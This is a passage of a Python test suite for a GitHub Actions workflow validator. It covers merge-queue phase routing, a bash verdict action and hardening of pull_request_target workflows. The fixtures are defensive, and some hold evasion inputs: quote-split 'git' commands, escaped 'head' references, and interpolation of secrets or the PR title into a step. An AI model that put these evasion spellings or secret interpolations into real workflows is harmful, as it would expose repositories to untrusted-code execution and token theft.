        check_phase_routing(_load(verify_manifest.REPO_ROOT, errors), gates, errors)
        self.assertEqual(errors, [])

    def test_workflow_outside_the_merge_queue_is_not_routed(self) -> None:
        bad = _PH_OK.replace("  merge_group:\n", "", 1).replace("if: always()", "if: success()")
        self.assertEqual(self.errors(bad), [])

    # (a) the `changes` phase outputs are the SSOT spelling.
    def test_phase_outputs_follow_the_ssot(self) -> None:
        for phase, excluded in verify_manifest.PHASE_EXCLUDES.items():
            value = verify_manifest.PHASE_OUTPUTS[phase]
            for event in excluded:
                self.assertIn(f"github.event_name != '{event}'", value)
            self.assertEqual(value.count("!="), len(excluded))

    def test_tests_output_admitting_the_pull_request_refused(self) -> None:
        self.assertRefused(
            "tests: ${{ github.event_name != 'pull_request' && github.event_name != 'push' }}",
            "tests: ${{ github.event_name != 'push' }}",
            "`changes` output 'tests' must be exactly",
        )

    def test_missing_phase_output_refused(self) -> None:
        self.assertRefused(
            "      post_merge: ${{ github.event_name != 'pull_request' && github.event_name != 'merge_group' }}\n",
            "",
            "`changes` output 'post_merge' must be exactly",
        )

    def test_conditional_changes_refused(self) -> None:
        self.assertRefused(
            "  changes:\n    runs-on: ubuntu-latest\n",
            "  changes:\n    runs-on: ubuntu-latest\n    if: github.event_name != 'push'\n",
            "`changes` must run on every event",
        )

    # (b)/(c) one phase marker, no raw event routing.
    def test_job_routing_on_the_event_refused(self) -> None:
        self.assertRefused(
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n",
            "if: needs.changes.outputs.tests == 'true' && github.event_name != 'merge_group'\n",
            "routes by event outside the phase markers",
        )

    def test_job_with_two_phase_markers_refused(self) -> None:
        self.assertRefused(
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n",
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.cheap == 'true'\n",
            "carries 2 phase markers",
        )

    def test_job_in_two_phases_by_disjunction_refused(self) -> None:
        self.assertRefused(
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n",
            "if: needs.changes.outputs.tests == 'true' || needs.changes.outputs.cheap == 'true'\n",
            "second disjunct must be exactly",
        )

    def test_job_without_a_phase_marker_refused(self) -> None:
        self.assertRefused(
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n",
            "if: needs.changes.outputs.code == 'true'\n",
            "carries 0 phase markers",
        )

    def test_job_with_needs_but_no_if_refused(self) -> None:
        self.assertRefused(
            "    needs: changes\n    if: needs.changes.outputs.cheap == 'true'\n",
            "    needs: changes\n",
            "has `needs:` but no phase `if:`",
        )

    def test_release_only_disjunct_on_a_tests_job_refused(self) -> None:
        self.assertRefused(
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n",
            "if: (needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true') "
            "|| needs.changes.outputs.release_only == 'true'\n",
            "on a cheap job",
        )

    def test_phase_marker_without_needing_changes_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, fmt, guard]\n",
            "    needs: [fmt, guard]\n",
            "does not need `changes`",
        )

    # (d) a later-phase work job never reports a required context itself.
    def test_required_context_from_a_tests_job_refused(self) -> None:
        errors = self.errors(_PH_OK, gates=_PH_GATES | {"test-run"})
        self.assertTrue(any("reports required context 'test-run' from the tests phase" in e for e in errors), errors)

    def test_required_context_from_a_post_merge_job_refused(self) -> None:
        errors = self.errors(_PH_OK, gates=_PH_GATES | {"asan"})
        self.assertTrue(any("reports required context 'asan' from the post_merge phase" in e for e in errors), errors)

    def test_tests_phase_job_no_required_verdict_aggregates_refused(self) -> None:
        self.assertRefused(
            "  test:\n",
            "  seal:\n"
            "    runs-on: ubuntu-latest\n"
            "    needs: changes\n"
            "    if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n"
            "    steps:\n      - run: echo seal\n"
            "  test:\n",
            "tests-phase job 'seal' is aggregated by no required phase verdict",
        )

    def test_tests_phase_job_behind_a_non_required_verdict_refused(self) -> None:
        errors = self.errors(_PH_OK, gates=_PH_GATES - {"test"})
        needle = "tests-phase job 'test-run' is aggregated by no required phase verdict"
        self.assertTrue(any(needle in e for e in errors), errors)

    # (e) the verdict's exact shape.
    def test_verdict_not_always_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, test-run]\n    if: always()\n",
            "    needs: [changes, test-run]\n    if: success()\n",
            "`if:` must be exactly `always()`",
        )

    def test_verdict_continue_on_error_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, test-run]\n    if: always()\n",
            "    needs: [changes, test-run]\n    if: always()\n    continue-on-error: true\n",
            "carries ['continue-on-error']",
        )

    def test_verdict_step_masked_refused(self) -> None:
        self.assertRefused(
            "      - name: Judge the aggregated jobs\n        uses: ./.github/actions/phase-verdict\n",
            "      - name: Judge the aggregated jobs\n        continue-on-error: true\n"
            "        uses: ./.github/actions/phase-verdict\n",
            "step 2 must be `uses: ./.github/actions/phase-verdict`",
        )

    def test_verdict_after_another_step_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, test-run]\n    if: always()\n    steps:\n",
            "    needs: [changes, test-run]\n    if: always()\n    steps:\n      - run: exit 0\n",
            "step 1 must be the pinned sparse checkout",
        )

    def test_later_step_masked_refused(self) -> None:
        self.assertRefused(
            "        if: needs.asan.result == 'success'\n",
            "        if: needs.asan.result == 'success'\n        continue-on-error: true\n",
            "step 3 carries `continue-on-error:`",
        )

    def test_verdict_over_changes_alone_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, asan]\n",
            "    needs: [changes]\n",
            "must list `changes` first",
        )

    def test_verdict_with_changes_not_first_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, test-run]\n",
            "    needs: [test-run, changes]\n",
            "must list `changes` first",
        )

    def test_results_missing_a_need_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, test-run]\n",
            "    needs: [changes, test-run, fmt]\n",
            "`results` must be",
        )

    def test_results_out_of_order_refused(self) -> None:
        self.assertRefused(
            "            changes=${{ needs.changes.result }}\n            test-run=${{ needs.test-run.result }}\n",
            "            test-run=${{ needs.test-run.result }}\n            changes=${{ needs.changes.result }}\n",
            "`results` must be",
        )

    def test_tier_from_another_phase_refused(self) -> None:
        self.assertRefused(
            "          tier: ${{ needs.changes.outputs.tests }}\n",
            "          tier: ${{ needs.changes.outputs.cheap }}\n",
            "`tier` must be the `changes` output for 'tests'",
        )

    def test_cheap_verdict_phase_refused(self) -> None:
        self.assertRefused(
            "          phase: tests\n          tier: ${{ needs.changes.outputs.tests }}\n",
            "          phase: cheap\n          tier: ${{ needs.changes.outputs.cheap }}\n",
            "`phase` must be one of",
        )

    def test_scope_naming_a_phase_refused(self) -> None:
        self.assertRefused(
            "          tier: ${{ needs.changes.outputs.tests }}\n          scope: ${{ needs.changes.outputs.code }}\n",
            "          tier: ${{ needs.changes.outputs.tests }}\n          scope: ${{ needs.changes.outputs.tests }}\n",
            "`scope` must be one `changes` scope output",
        )

    def test_aggregated_job_on_another_scope_refused(self) -> None:
        self.assertRefused(
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'\n",
            "if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.release_only == 'true'\n",
            "aggregates 'test-run', whose `if:` must be exactly",
        )

    def test_aggregated_cheap_job_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, test-run]\n",
            "    needs: [changes, fmt]\n",
            "aggregates 'fmt', whose `if:` must be exactly",
        )

    # (e2) an aggregated job keyed on another declared scope is named in `scopes`.
    _NARROW_OLD = (
        "      code: ${{ steps.classify.outputs.code != 'false' }}\n",
        "  test:\n    runs-on: ubuntu-latest\n    needs: [changes, test-run]\n",
        "            test-run=${{ needs.test-run.result }}\n",
        "          scope: ${{ needs.changes.outputs.code }}\n  asan:\n",
    )

    def narrowed(self, scopes: str | None, *, job_scope: str = "mobile", declare: bool = True) -> str:
        """`_PH_OK` with a `mob-run` job keyed on `job_scope` under the `test` verdict."""
        content = _PH_OK
        for old in self._NARROW_OLD:
            self.assertEqual(content.count(old), 1, old)
        if declare:
            content = content.replace(
                self._NARROW_OLD[0],
                self._NARROW_OLD[0] + "      mobile: ${{ steps.classify.outputs.mobile != 'false' }}\n",
            )
        content = content.replace(
            self._NARROW_OLD[1],
            "  mob-run:\n    runs-on: ubuntu-latest\n    needs: [changes, fmt, guard]\n"
            f"    if: needs.changes.outputs.tests == 'true' && needs.changes.outputs.{job_scope} == 'true'\n"
            "    steps:\n      - run: echo mob\n"
            "  test:\n    runs-on: ubuntu-latest\n    needs: [changes, test-run, mob-run]\n",
        )
        content = content.replace(
            self._NARROW_OLD[2],
            self._NARROW_OLD[2] + "            mob-run=${{ needs.mob-run.result }}\n",
        )
        if scopes is not None:
            content = content.replace(
                self._NARROW_OLD[3],
                f"          scope: ${{{{ needs.changes.outputs.code }}}}\n          scopes: {scopes}\n  asan:\n",
            )
        return content

    def test_narrowed_job_named_in_scopes_passes(self) -> None:
        self.assertEqual(self.errors(self.narrowed("mob-run=${{ needs.changes.outputs.mobile }}")), [])

    def test_narrowed_job_missing_from_scopes_refused(self) -> None:
        errors = self.errors(self.narrowed(None))
        self.assertTrue(any("`scopes` must be" in e for e in errors), errors)

    def test_scopes_pair_reading_another_output_refused(self) -> None:
        errors = self.errors(self.narrowed("mob-run=${{ needs.changes.outputs.code }}"))
        self.assertTrue(any("`scopes` must be" in e for e in errors), errors)

    def test_narrowed_job_on_an_undeclared_output_refused(self) -> None:
        errors = self.errors(self.narrowed("mob-run=${{ needs.changes.outputs.mobile }}", declare=False))
        self.assertTrue(any("aggregates 'mob-run', whose `if:` must be exactly" in e for e in errors), errors)

    def test_narrowed_job_on_release_only_refused(self) -> None:
        errors = self.errors(self.narrowed("mob-run=${{ needs.changes.outputs.release_only }}", job_scope="release_only"))
        self.assertTrue(any("aggregates 'mob-run', whose `if:` must be exactly" in e for e in errors), errors)

    def test_scopes_without_a_narrowed_job_refused(self) -> None:
        self.assertRefused(
            "          scope: ${{ needs.changes.outputs.code }}\n  asan:\n",
            "          scope: ${{ needs.changes.outputs.code }}\n"
            "          scopes: test-run=${{ needs.changes.outputs.code }}\n  asan:\n",
            "sets `scopes` but every aggregated job keys on `scope`",
        )

    # (f) a job needs only jobs that run on every event it runs on.
    def test_cheap_job_needing_a_tests_job_refused(self) -> None:
        self.assertRefused(
            "    needs: [changes, fmt]\n",
            "    needs: [changes, fmt, test-run]\n",
            "job 'floor' (cheap) needs 'test-run' (tests)",
        )

    def test_post_merge_job_needing_a_tests_job_refused(self) -> None:
        self.assertRefused(
            "    needs: changes\n    if: needs.changes.outputs.post_merge == 'true'",
            "    needs: [changes, test-run]\n    if: needs.changes.outputs.post_merge == 'true'",
            "job 'asan' (post_merge) needs 'test-run' (tests)",
        )

    def test_job_needing_a_verdict_refused(self) -> None:
        self.assertRefused(
            "    needs: changes\n    if: needs.changes.outputs.post_merge == 'true'",
            "    needs: [changes, test]\n    if: needs.changes.outputs.post_merge == 'true'",
            "needs phase verdict 'test'",
        )

    # The macOS proofs: post-merge `nightly-gate` jobs, never a required
    # context themselves, never needing a cheap-phase job.
    _MAC_SEATBELT = "macos-arm64 (sandbox-exec / Seatbelt)"

    def _with_macos(self, job: str) -> str:
        self.assertIn("  cancel:\n", _PH_OK)
        quick = (
            "  quick-check:\n"
            "    runs-on: ubuntu-latest\n"
            "    needs: changes\n"
            "    if: needs.changes.outputs.cheap == 'true'\n"
            "    steps:\n      - run: echo check\n"
        )
        return _PH_OK.replace("  cancel:\n", quick + job + "  cancel:\n", 1)

    def _macos_job(self, jid: str, *, phase: str, needs: str = "changes", name: str | None = None) -> str:
        return (
            f"  {jid}:\n"
            + (f"    name: {name}\n" if name else "")
            + "    runs-on: macos-latest\n"
            f"    needs: {needs}\n"
            f"    if: needs.changes.outputs.{phase} == 'true' && needs.changes.outputs.code == 'true'\n"
            "    steps:\n      - run: echo proof\n"
        )

    def test_post_merge_macos_proofs_pass(self) -> None:
        content = self._with_macos(
            self._macos_job("macos-arm64-jail", phase="post_merge", name=self._MAC_SEATBELT)
            + self._macos_job("wasi-confinement-macos", phase="post_merge")
        )
        self.assertEqual(self.errors(content), [])

    def test_post_merge_macos_proof_reporting_a_gate_refused(self) -> None:
        content = self._with_macos(self._macos_job("macos-arm64-jail", phase="post_merge", name=self._MAC_SEATBELT))
        errors = self.errors(content, gates=_PH_GATES | {self._MAC_SEATBELT})
        needle = f"reports required context {self._MAC_SEATBELT!r} from the post_merge phase"
        self.assertTrue(any(needle in e for e in errors), errors)

    def test_tests_phase_macos_proof_without_a_verdict_refused(self) -> None:
        content = self._with_macos(self._macos_job("wasi-confinement-macos", phase="tests"))
        errors = self.errors(content)
        needle = "tests-phase job 'wasi-confinement-macos' is aggregated by no required phase verdict"
        self.assertTrue(any(needle in e for e in errors), errors)

    def test_post_merge_macos_proof_needing_quick_check_refused(self) -> None:
        content = self._with_macos(
            self._macos_job("wasi-confinement-macos", phase="post_merge", needs="[changes, quick-check]")
        )
        errors = self.errors(content)
        needle = "job 'wasi-confinement-macos' (post_merge) needs 'quick-check' (cheap)"
        self.assertTrue(any(needle in e for e in errors), errors)

    def test_check_8_still_refuses_a_bare_pr_tier(self) -> None:
        """The canonical phase outputs are exempt from check 8's bare-PR lint;
        any other spelling still trips it."""
        _write(os.path.join(self.root, "workflows", "ci.yml"), _PH_OK)
        errors: list[str] = []
        check_merge_queue(_load(self.root, errors), set(), errors)
        self.assertEqual(errors, [])
        bad = _PH_OK.replace(
            "needs.changes.outputs.cheap == 'true'\n    steps:\n      - run: echo fmt",
            "github.event_name != 'pull_request'\n    steps:\n      - run: echo fmt",
            1,
        )
        self.assertNotEqual(bad, _PH_OK)
        _write(os.path.join(self.root, "workflows", "ci.yml"), bad)
        errors = []
        check_merge_queue(_load(self.root, errors), set(), errors)
        self.assertTrue(any("without `&& github.event_name != 'merge_group'`" in e for e in errors), errors)


def _phase_verdict_script() -> str:
    import yaml

    with open(os.path.join(HERE, "..", "actions", "phase-verdict", "action.yml")) as f:
        action = yaml.safe_load(f)
    steps = action["runs"]["steps"]
    assert len(steps) == 1 and steps[0]["shell"] == "bash"
    return steps[0]["run"]


class TestPhaseVerdictAction(unittest.TestCase):
    """The composite every check-11 verdict runs: fails closed on any event
    of its phase unless every aggregated job succeeded."""

    SCRIPT = _phase_verdict_script()

    def run_verdict(self, event: str, results: str, *, phase: str = "tests", tier: str | None = None,
                    scope: str = "true") -> subprocess.CompletedProcess[str]:
        if tier is None:
            tier = "false" if event in verify_manifest.PHASE_EXCLUDES[phase] else "true"
        env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "GITHUB_EVENT_NAME": event,
            "RESULTS": results,
            "PHASE": phase,
            "TIER": tier,
            "SCOPE": scope,
        }
        return subprocess.run(["bash", "-c", self.SCRIPT], env=env, capture_output=True, text=True, timeout=30)

    def assertPasses(self, *a: object, **kw: object) -> None:
        r = self.run_verdict(*a, **kw)  # type: ignore[arg-type]
        self.assertEqual(r.returncode, 0, r.stderr)

    def assertFails(self, needle: str, *a: object, **kw: object) -> None:
        r = self.run_verdict(*a, **kw)  # type: ignore[arg-type]
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertIn(needle, r.stderr)

    def test_queue_run_with_every_job_green_passes(self) -> None:
        self.assertPasses("merge_group", "changes=success a=success b=success")

    def test_queue_run_with_a_red_job_fails(self) -> None:
        for bad in ("failure", "cancelled"):
            self.assertFails(f"b={bad}", "merge_group", f"changes=success a=success b={bad}")

    def test_queue_run_with_a_skipped_job_fails(self) -> None:
        self.assertFails("must run every aggregated job: b=skipped", "merge_group",
                         "changes=success a=success b=skipped")

    def test_post_merge_push_with_a_skipped_job_fails(self) -> None:
        self.assertFails("must run every aggregated job", "push", "changes=success a=skipped", phase="post_merge")

    def test_pull_request_skip_is_vacuous(self) -> None:
        self.assertPasses("pull_request", "changes=success a=skipped b=skipped")

    def test_pull_request_red_still_fails(self) -> None:
        self.assertFails("a=failure", "pull_request", "changes=success a=failure")

    def test_out_of_scope_skip_is_vacuous_but_red_fails(self) -> None:
        self.assertPasses("merge_group", "changes=success a=skipped", scope="false")
        self.assertFails("a=cancelled", "merge_group", "changes=success a=cancelled", scope="false")

    def test_tier_disagreeing_with_the_event_fails(self) -> None:
        self.assertFails("disagrees with event", "merge_group", "changes=success a=skipped", tier="false")
        self.assertFails("disagrees with event", "pull_request", "changes=success a=success", tier="true")

    def test_red_or_skipped_classifier_fails(self) -> None:
        for bad in ("failure", "cancelled", "skipped"):
            self.assertFails("first pair must be changes=success", "pull_request", f"changes={bad} a=skipped")

    def test_changes_not_first_fails(self) -> None:
        self.assertFails("first pair must be changes=success", "merge_group", "a=success changes=success")

    def test_malformed_or_empty_results_fail(self) -> None:
        self.assertFails("malformed result pair", "merge_group", "changes=success a")
        self.assertFails("no aggregated job besides changes", "merge_group", "changes=success")
        self.assertFails("no aggregated job besides changes", "merge_group", "")

    def test_bad_flags_fail(self) -> None:
        self.assertFails("unknown phase", "merge_group", "changes=success a=success", phase="cheap", tier="true")
        self.assertFails("phase flag is neither", "merge_group", "changes=success a=success", tier="")
        self.assertFails("scope flag is neither", "merge_group", "changes=success a=success", scope="")

    def test_event_membership_matches_the_phase_ssot(self) -> None:
        """The composite derives phase membership from the event on its own;
        it agrees with `PHASE_EXCLUDES` (the `changes` outputs' source) on
        every trigger, so neither can drift from the other."""
        events = ("pull_request", "merge_group", "push", "schedule", "workflow_dispatch")
        for phase in verify_manifest.VERDICT_PHASES:
            for event in events:
                member = event not in verify_manifest.PHASE_EXCLUDES[phase]
                with self.subTest(phase=phase, event=event):
                    self.assertPasses(event, "changes=success a=success", phase=phase,
                                      tier="true" if member else "false")
                    self.assertFails("disagrees with event", event, "changes=success a=success", phase=phase,
                                     tier="false" if member else "true")


class TestPullRequestTarget(unittest.TestCase):
    """Check 12a: a pull_request_target workflow provably runs no head code."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.fx = WorkflowFixture(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str) -> list[str]:
        self.fx.workflow("prt.yml", content)
        errors: list[str] = []
        check_pull_request_target(_load(self.fx.root, errors), errors)
        return errors

    def assertRefused(self, content: str, needle: str) -> None:
        errors = self.errors(content)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_head_free_workflow_passes(self) -> None:
        self.assertEqual(self.errors(_PRT_OK), [])

    def test_workflow_without_pull_request_target_ignored(self) -> None:
        self.assertEqual(self.errors(_PRT_OK.replace("  pull_request_target:\n    types: [opened, synchronize]\n", "  pull_request:\n") + "      - uses: actions/checkout@v4\n"), [])

    def test_checkout_refused(self) -> None:
        self.assertRefused(_PRT_OK + "      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n", "no action runs under")

    def test_local_action_refused(self) -> None:
        self.assertRefused(_PRT_OK + "      - uses: ./.github/actions/x\n", "no action runs under")

    def test_unrecognised_on_naming_pull_request_target_refused(self) -> None:
        bad = _PRT_OK.replace(
            "on:\n  pull_request_target:\n    types: [opened, synchronize]\n  merge_group:\n",
            "on: [pull_request_target, 1]\n",
        )
        self.assertRefused(bad, "no recognised shape but names `pull_request_target`")

    def test_reusable_workflow_refused(self) -> None:
        bad = _PRT_OK + "  reuse:\n    uses: ./.github/workflows/other.yml\n"
        self.assertRefused(bad, "calls a reusable workflow")

    def test_head_ref_expression_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "echo ${{ github.head_ref }}")
        self.assertRefused(bad, "names the PR head")
        self.assertRefused(bad, "interpolates 'github.head_ref'")

    def test_head_sha_env_refused(self) -> None:
        self.assertRefused(_PRT_OK.replace("$GITHUB_SHA", "$GITHUB_HEAD_REF"), "names the PR head")

    def test_head_via_event_json_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "jq -r .pull_request.HEAD.sha \"$GITHUB_EVENT_PATH\"")
        self.assertRefused(bad, "names the PR head")

    def test_head_word_escaped_in_scalar_refused(self) -> None:
        # A double-quoted YAML escape hides `head` from the raw text; the parsed
        # scalar still names it.
        bad = _PRT_OK.replace("run: |\n          set -euo pipefail\n", 'run: "echo \\x68ead\\n"\n        x: |\n          y\n')
        self.assertRefused(bad, "names the PR head")

    def test_merge_commit_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "echo merge_commit_sha")
        self.assertRefused(bad, "names the PR head")

    def test_pull_ref_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "echo refs/pull/1/merge")
        self.assertRefused(bad, "names the PR head")

    def test_git_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "git fetch origin")
        self.assertRefused(bad, "runs `git`")

    def test_gh_pr_checkout_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "gh pr checkout 1")
        self.assertRefused(bad, "other than `gh api`")

    def test_gh_repo_clone_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "gh repo clone x")
        self.assertRefused(bad, "other than `gh api`")

    def test_quote_split_git_refused(self) -> None:
        for spelling in ('g""it fetch origin', "'git' fetch origin", "g\\it fetch origin"):
            with self.subTest(spelling=spelling):
                self.assertRefused(_PRT_OK.replace("set -euo pipefail", spelling), "runs `git`")

    def test_quote_split_gh_refused(self) -> None:
        for spelling in ('"gh" pr checkout 1', 'gh "pr" checkout 1', "g''h repo clone x"):
            with self.subTest(spelling=spelling):
                self.assertRefused(_PRT_OK.replace("set -euo pipefail", spelling), "other than `gh api`")

    def test_quote_split_git_in_heredoc_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "bash <<'EOF'\n          g\"\"it fetch origin\n          EOF")
        self.assertRefused(bad, "runs `git`")

    def test_quote_split_head_refused(self) -> None:
        self.assertRefused(_PRT_OK.replace("set -euo pipefail", 'echo "$GITHUB_HE""AD_REF"'), "names the PR head")

    def test_quoted_gh_api_admitted(self) -> None:
        self.assertEqual(self.errors(_PRT_OK.replace("gh api", '"gh" api')), [])

    def test_secrets_refused(self) -> None:
        bad = _PRT_OK.replace("${{ github.token }}", "${{ secrets.GITHUB_TOKEN }}")
        self.assertRefused(bad, "names `secrets`")
        self.assertRefused(bad, "interpolates")

    def test_pr_title_expression_refused(self) -> None:
        bad = _PRT_OK.replace("set -euo pipefail", "echo \"${{ github.event.pull_request.title }}\"")
        self.assertRefused(bad, "interpolates 'github.event.pull_request.title'")

    def test_token_any_case_admitted(self) -> None:
        self.assertEqual(self.errors(_PRT_OK.replace("${{ github.token }}", "${{ GitHub.TOKEN }}")), [])

    def test_ungrammatical_expression_refused(self) -> None:
        bad = _PRT_OK.replace("${{ github.token }}", "${{ github.token ) }}")
        self.assertRefused(bad, "outside the grammar")

    def test_token_call_argument_refused(self) -> None:
        bad = _PRT_OK.replace("${{ github.token }}", "${{ format('{0}', github.token) }}")
        self.assertRefused(bad, "interpolates")

    def test_indexed_token_refused(self) -> None:
        bad = _PRT_OK.replace("${{ github.token }}", "${{ github['token'] }}")
        self.assertRefused(bad, "interpolates")

    def test_whitespace_normalised_token_admitted(self) -> None:
        self.assertEqual(self.errors(_PRT_OK.replace("${{ github.token }}", "${{   github.token   }}")), [])

    def test_missing_permissions_refused(self) -> None:
        bad = _PRT_OK.replace("permissions:\n  contents: read\n  pull-requests: read\n", "")
        self.assertRefused(bad, "declares no top-level `permissions:`")

    def test_top_level_write_refused(self) -> None:
        bad = _PRT_OK.replace("pull-requests: read", "pull-requests: write")
        self.assertRefused(bad, "top-level `permissions:` must be read-only")

    def test_write_all_refused(self) -> None:
        bad = _PRT_OK.replace("permissions:\n  contents: read\n  pull-requests: read\n", "permissions: write-all\n")
        self.assertRefused(bad, "top-level `permissions:` must be read-only")

    def test_job_level_write_refused(self) -> None:
        bad = _PRT_OK.replace("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    permissions:\n      statuses: write\n")
        self.assertRefused(bad, "job 'check' `permissions:` must be read-only")

    def test_list_form_trigger_refused(self) -> None:
        bad = _PRT_OK.replace(
            "on:\n  pull_request_target:\n    types: [opened, synchronize]\n  merge_group:\n",
            "on: [pull_request_target]\n",
        ) + "      - uses: actions/checkout@v4\n"
        self.assertRefused(bad, "no action runs under")

    def test_string_form_trigger_refused(self) -> None:
        bad = _PRT_OK.replace(
            "on:\n  pull_request_target:\n    types: [opened, synchronize]\n  merge_group:\n",
            "on: pull_request_target\n",
        ) + "      - uses: actions/checkout@v4\n"
        self.assertRefused(bad, "no action runs under")

    def test_live_workflows_pass(self) -> None:
        errors: list[str] = []
        check_pull_request_target(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_live_trust_root_diff_is_head_free_under_both_triggers(self) -> None:
        with open(os.path.join(os.path.dirname(HERE), "workflows", "trust-root-diff.yml")) as f:
            live = f.read()
        self.assertIn("pull_request_target", live)
        self.assertEqual(self.errors(live), [])
        errors: list[str] = []
        check_merge_queue(_load(self.fx.root, errors), {"prt.yml"}, errors)
        self.assertEqual(errors, [])


# `_PRT_OK` naming the protected tree the way `trust-root-diff.yml` does: it
# fetches `.github/ci/*` through the REST API into the runner temp directory.
_PRT_TREE = _PRT_OK.replace(
    '          gh api "repos/$GITHUB_REPOSITORY/contents/x?ref=$GITHUB_SHA" > "$RUNNER_TEMP/x"\n',
    "          for f in .github/ci/trust_roots.py .github/CODEOWNERS; do\n"
    '            gh api "repos/$GITHUB_REPOSITORY/contents/$f?ref=$GITHUB_SHA" > "$RUNNER_TEMP/${f##*/}"\n'
    "          done\n",
)
_NOT_CLOSED = "but is not itself one of"
_WRITES_TREE = "writes into .github/ci/"


class TestHeadFreeExemption(unittest.TestCase):
    """Check 7 over a head-free workflow (`head_free`): its workspace holds no
    checkout, so the ordering rule's step half and the write scan are not
    asked of it — and no other workflow earns that."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.fx = WorkflowFixture(self._tmp.name)

    def errors(self, content: str) -> list[str]:
        self.fx.workflow("prt.yml", content)
        return self.fx.errors()

    def assertRefused(self, content: str, *needles: str) -> None:
        errors = self.errors(content)
        for needle in needles:
            self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_fixture_names_the_tree(self) -> None:
        self.assertIn(".github/ci/trust_roots.py", _PRT_TREE)
        self.assertNotIn("contents/x?", _PRT_TREE)

    def test_head_free_workflow_naming_the_tree_passes(self) -> None:
        self.assertEqual(self.errors(_PRT_TREE), [])

    def test_live_trust_root_diff_passes(self) -> None:
        with open(os.path.join(verify_manifest.REPO_ROOT, "workflows", "trust-root-diff.yml")) as f:
            live = f.read()
        self.assertIn(".github/ci/trust_roots.py", live)
        self.assertEqual(self.errors(live), [])

    def test_live_workspaces(self) -> None:
        vm = verify_manifest
        errors: list[str] = []
        wfs = {wf.fname: wf.workspace for wf in _load(vm.REPO_ROOT, errors).workflows}
        self.assertEqual(errors, [])
        self.assertEqual(sorted(f for f, w in wfs.items() if w is vm.Workspace.NONE), ["trust-root-diff.yml"])
        self.assertIs(wfs["ci.yml"], vm.Workspace.CHECKOUT)

    def test_leading_checkout_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("    steps:\n", f"    steps:\n      - name: Checkout\n        uses: {_CHECKOUT}\n")
        self.assertRefused(bad, _NOT_CLOSED)

    def test_trailing_checkout_revokes_the_exemption(self) -> None:
        self.assertRefused(_PRT_TREE + f"      - uses: {_CHECKOUT}\n", _NOT_CLOSED)

    def test_git_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("set -euo pipefail", "set -euo pipefail\n          git fetch origin")
        self.assertRefused(bad, _NOT_CLOSED)

    def test_quote_split_git_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("set -euo pipefail", 'set -euo pipefail\n          g""it fetch origin')
        self.assertRefused(bad, _NOT_CLOSED)

    def test_write_scan_runs_once_the_exemption_is_revoked(self) -> None:
        bad = _PRT_TREE.replace(
            "set -euo pipefail", "set -euo pipefail\n          git init\n          cp x .github/ci/y.py"
        )
        self.assertRefused(bad, _WRITES_TREE, _NOT_CLOSED)

    def test_secrets_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("${{ github.token }}", "${{ secrets.GITHUB_TOKEN }}")
        self.assertRefused(bad, _NOT_CLOSED)

    def test_pull_request_workflow_naming_the_tree_refused(self) -> None:
        bad = _PRT_TREE.replace("  pull_request_target:\n", "  pull_request:\n")
        self.assertNotIn("pull_request_target", bad)
        self.assertRefused(bad, _NOT_CLOSED, _WRITES_TREE)

    def test_push_workflow_naming_the_tree_refused(self) -> None:
        bad = _PRT_TREE.replace("  pull_request_target:\n    types: [opened, synchronize]\n", "  push:\n")
        self.assertNotIn("pull_request_target", bad)
        self.assertRefused(bad, _NOT_CLOSED, _WRITES_TREE)

    def test_job_masking_refused(self) -> None:
        for key in ("continue-on-error: true", "if: github.event_name == 'merge_group'"):
            with self.subTest(key=key):
                bad = _PRT_TREE.replace("    runs-on: ubuntu-latest\n", f"    runs-on: ubuntu-latest\n    {key}\n")
                self.assertRefused(bad, "a skipped or failure-ignored job")

    def test_job_needs_refused(self) -> None:
        bad = _PRT_TREE.replace("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    needs: other\n")
        bad += "  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n"
        self.assertRefused(bad, "with needs: ['other']")

    def test_self_hosted_runner_refused(self) -> None:
        bad = _PRT_TREE.replace("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n")
